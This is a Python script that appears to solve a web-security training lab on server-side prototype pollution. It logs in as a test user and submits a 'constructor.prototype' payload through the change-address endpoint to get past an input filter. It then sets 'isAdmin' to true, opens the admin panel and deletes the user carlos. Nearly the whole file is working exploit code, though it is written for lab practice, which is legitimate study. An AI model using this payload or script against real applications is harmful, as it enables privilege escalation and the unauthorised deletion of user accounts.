# python prototype_pollution_solution_8.py -t https://0afb00ff03f183fb80c94f23001c0063.web-security-academy.net/ -u wiener -p peter --proxy http://127.0.0.1:8080

import httpx
import argparse
import re


class PrototypePollutionExploit:
    def __init__(self, target_url, username, password, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password
        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=True
        )

    def extract_csrf_token(self, html_text):
        match = re.findall(r'(?<=name="csrf"\svalue=")[^"]+', html_text)
        return match[0] if match else None

    def login(self):
        res = self.session.get(f"{self.url}/login")
        csrf = self.extract_csrf_token(res.text)

        data = {
            "username": self.username,
            "password": self.password
        }
        if csrf:
            data["csrf"] = csrf

        res = self.session.post(
            f"{self.url}/login",
            json=data
        )
        return res

    def get_session_cookie(self):
        for cookie in self.session.cookies.jar:
            if cookie.name == "session":
                return cookie.value
        return None

    def change_address(self, prototype_payload=None):
        session_id = self.get_session_cookie()
        body = {
            "address_line_1": "Wiener HQ",
            "address_line_2": "One Wiener Way",
            "city": "Wienerville",
            "postcode": "BU1 1RP",
            "country": "UK",
            "sessionId": session_id
        }
        if prototype_payload:
            body["constructor"] = {"prototype": prototype_payload}

        res = self.session.post(
            f"{self.url}/my-account/change-address",
            json=body
        )
        return res

    def confirm_prototype_pollution_reflection(self, value="payload"):
        res = self.change_address(prototype_payload={"test": value})
        return res, value in res.text

    def escalate_privilege(self):
        res = self.change_address(prototype_payload={"isAdmin": True})
        return res, '"isAdmin":true' in res.text

    def access_admin(self):
        res = self.session.get(f"{self.url}/admin")
        return res, "/admin/delete?username=carlos" in res.text

    def delete_carlos(self):
        res = self.session.get(f"{self.url}/admin/delete?username=carlos")
        return res

    def check_solved(self):
        return "Congratulations, you solved the lab!" in self.session.get(f"{self.url}/").text


def main():
    parser = argparse.ArgumentParser(description="Lab: Bypassing flawed input filters for server-side prototype pollution")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Valid username (wiener)")
    parser.add_argument("-p", "--password", required=True, help="Valid password (peter)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()

    exploit = PrototypePollutionExploit(args.target, args.username, args.password, args.proxy)

    print("\n[*] STEP 1: Login as wiener")
    res = exploit.login()
    print(f"[*] Login → {res.status_code}")
    print(f"[*] Session cookie: {exploit.get_session_cookie()}")

    print("\n[*] STEP 2: Bypass filter with constructor.prototype — confirm reflection")
    res, reflected = exploit.confirm_prototype_pollution_reflection("payload")
    print(f"[*] Change address → {res.status_code}")
    print(f"[*] Reflected 'payload' in response: {reflected}")

    print("\n[*] STEP 3: Escalate privilege via constructor.prototype.isAdmin=true")
    res, admin_reflected = exploit.escalate_privilege()
    print(f"[*] Change address → {res.status_code}")
    print(f"[*] 'isAdmin':true reflected: {admin_reflected}")

    print("\n[*] STEP 4: Access admin panel")
    res, admin_panel = exploit.access_admin()
    print(f"[*] GET /admin → {res.status_code}")
    print(f"[*] Admin panel accessible: {admin_panel}")

    if admin_panel:
        print("\n[*] STEP 5: Delete carlos")
        res = exploit.delete_carlos()
        print(f"[*] GET /admin/delete?username=carlos → {res.status_code}")

    print("\n[*] STEP 6: Check lab status")
    if exploit.check_solved():
        print("[+] Solved lab!")
    else:
        print("[!] check_solved() failed — likely no session cookie (expected)")
        print(f"    Open in browser: {exploit.url}")


if __name__ == "__main__":
    main()